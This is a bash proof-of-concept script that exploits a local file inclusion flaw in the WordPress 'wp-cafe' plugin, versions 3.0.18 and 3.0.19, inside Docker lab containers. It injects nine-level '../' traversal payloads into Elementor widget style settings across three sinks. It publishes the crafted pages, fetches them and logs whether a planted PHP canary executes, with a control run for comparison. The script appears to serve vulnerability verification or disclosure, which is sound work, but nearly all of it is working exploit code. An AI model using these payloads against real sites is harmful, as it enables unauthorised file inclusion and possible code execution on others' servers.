#!/usr/bin/env bash
set -uo pipefail
cd "$(dirname "$0")"

EV="evidence"
mkdir -p "$EV"

P6='../../../../../../tmp/wpc-canary'
P9="$(printf '../%.0s' $(seq 1 9))tmp/wpc-canary"

for c in wp18 wp19; do
  docker exec "$c" sh -c 'printf "<?php echo \"WPCAFE-LFI-CANARY\";" > /tmp/wpc-canary.php'
  docker exec "$c" sh -c 'mkdir -p /var/www/html/tmp; printf "<?php echo \"WPCAFE-LFI-CANARY\";" > /var/www/html/tmp/wpc-canary.php'
done

TID18=$(docker exec wp18 wp term get product_cat lab-menu --field=term_id --allow-root --path=/var/www/html 2>/dev/null || echo 0)
TID19=$(docker exec wp19 wp term get product_cat lab-menu --field=term_id --allow-root --path=/var/www/html 2>/dev/null || echo 0)

settings_for() {
  case "$1" in
    wpc-menu|wpc-location-menu) printf '{"food_menu_style":"%s"}' "$2" ;;
    wpc-menu-tab|wpc-food-location) printf '{"food_tab_menu_style":"%s","food_menu_tabs":[{"post_cats":[%s],"tab_title":"Lab Tab"}]}' "$2" "$3" ;;
  esac
}

base_for() {
  case "$1" in
    wpc-menu|wpc-location-menu) echo '/var/www/html/wp-content/plugins/wp-cafe/widgets/wpc-menus-list/style/' ;;
    *) echo '/var/www/html/wp-content/plugins/wp-cafe/widgets/wpc-food-menu-tab/style/' ;;
  esac
}

resolve() {
  local cont="$1" base="$2" payload="$3"
  docker exec "$cont" php -r 'echo realpath($argv[1].$argv[2].".php") ?: "UNRESOLVED";' "$base" "$payload" 2>/dev/null
}

run_one() {
  local cont="$1" port="$2" wtype="$3" payload="$4" out="$5" label="$6" sink="$7" tid="$8"
  local settings data b64 url body code count excerpt resolved
  settings=$(settings_for "$wtype" "$payload" "$tid")
  data=$(printf '[{"id":"sec00001","elType":"section","settings":[],"elements":[{"id":"col00001","elType":"column","settings":{"_column_size":100,"_inline_size":null},"elements":[{"id":"wid00001","elType":"widget","widgetType":"%s","settings":%s}],"isInner":false}],"isInner":false}]' "$wtype" "$settings")
  b64=$(printf '%s' "$data" | base64 -w0)
  url=$(docker exec -e B64="$b64" "$cont" wp eval '
    $data = base64_decode( getenv("B64") );
    $slug = "lfi-" . substr( md5( uniqid("", true) ), 0, 10 );
    $id = wp_insert_post( [ "post_type" => "page", "post_status" => "publish", "post_title" => "LFI test", "post_name" => $slug ] );
    update_post_meta( $id, "_elementor_data", wp_slash( $data ) );
    update_post_meta( $id, "_elementor_edit_mode", "builder" );
    update_post_meta( $id, "_elementor_template_type", "wp-page" );
    update_post_meta( $id, "_elementor_version", "3.30.0" );
    echo get_permalink( $id );
  ' --allow-root --path=/var/www/html)
  url=$(echo "$url" | tr -d '\r')
  body=$(curl -sS "$url")
  code=$(curl -sS -o /dev/null -w '%{http_code}' "$url")
  count=$(printf '%s' "$body" | grep -c 'WPCAFE-LFI-CANARY' || true)
  excerpt=$(printf '%s' "$body" | grep -o '.\{0,80\}WPCAFE-LFI-CANARY.\{0,60\}' | head -3 || true)
  resolved=$(resolve "$cont" "$(base_for "$wtype")" "$payload")
  {
    echo "=== $label ==="
    echo "time:            $(date -Is)"
    echo "container:       $cont   base_url: http://127.0.0.1:$port"
    echo "sink:            $sink"
    echo "widgetType:      $wtype"
    echo "settings:        $settings"
    echo "payload:         $payload"
    echo "resolved_path:   $resolved"
    echo "page_permalink:  $url"
    echo "http_status:     $code"
    echo "canary_count:    $count"
    echo "verdict:         $([ "${count:-0}" -gt 0 ] && echo FIRED || echo NO-FIRE)"
    echo "--- canary context ---"
    printf '%s\n' "$excerpt"
    echo "--- full response body ---"
    printf '%s\n' "$body"
    echo "--- end response ---"
  } > "$out"
  echo "RESULT $label | sink=$sink payload=$payload resolved=$resolved http=$code canary=${count:-0} -> $out"
}

echo "[*] Depth check (style/ is 9 levels below /):"
echo "    P6 = 6 x '../' -> $(resolve wp18 "$(base_for wpc-menu)" "$P6")"
echo "    P9 = 9 x '../' -> $(resolve wp18 "$(base_for wpc-menu)" "$P9")"
echo

echo "[*] Sink A (wpc-menu / food_menu_style) ..."
run_one wp18 8018 wpc-menu "$P9" "$EV/lfi-sink-a-3018.log" "Sink A - wp-cafe 3.0.18 - wp18" A "$TID18"
run_one wp19 8019 wpc-menu "$P9" "$EV/lfi-sink-a-3019.log" "Sink A - wp-cafe 3.0.19 - wp19" A "$TID19"

echo "[*] Sink B (wpc-location-menu / food_menu_style) ..."
run_one wp18 8018 wpc-location-menu "$P9" "$EV/lfi-sink-b-3018.log" "Sink B - wp-cafe 3.0.18 - wp18" B "$TID18"
run_one wp19 8019 wpc-location-menu "$P9" "$EV/lfi-sink-b-3019.log" "Sink B - wp-cafe 3.0.19 - wp19" B "$TID19"

echo "[*] Sink C (wpc-menu-tab / food_tab_menu_style) ..."
run_one wp18 8018 wpc-menu-tab "$P9" "$EV/lfi-sink-c-3018.log" "Sink C - wp-cafe 3.0.18 - wp18" C "$TID18"
run_one wp19 8019 wpc-menu-tab "$P9" "$EV/lfi-sink-c-3019.log" "Sink C - wp-cafe 3.0.19 - wp19" C "$TID19"

echo
echo "[*] Control (valid style 'style-1', expect NO-FIRE) ..."
run_one wp18 8018 wpc-menu "style-1" "$EV/lfi-control-style1-3018.log" "Control - wp-cafe 3.0.18 - wp18" control "$TID18"
run_one wp19 8019 wpc-menu "style-1" "$EV/lfi-control-style1-3019.log" "Control - wp-cafe 3.0.19 - wp19" control "$TID19"
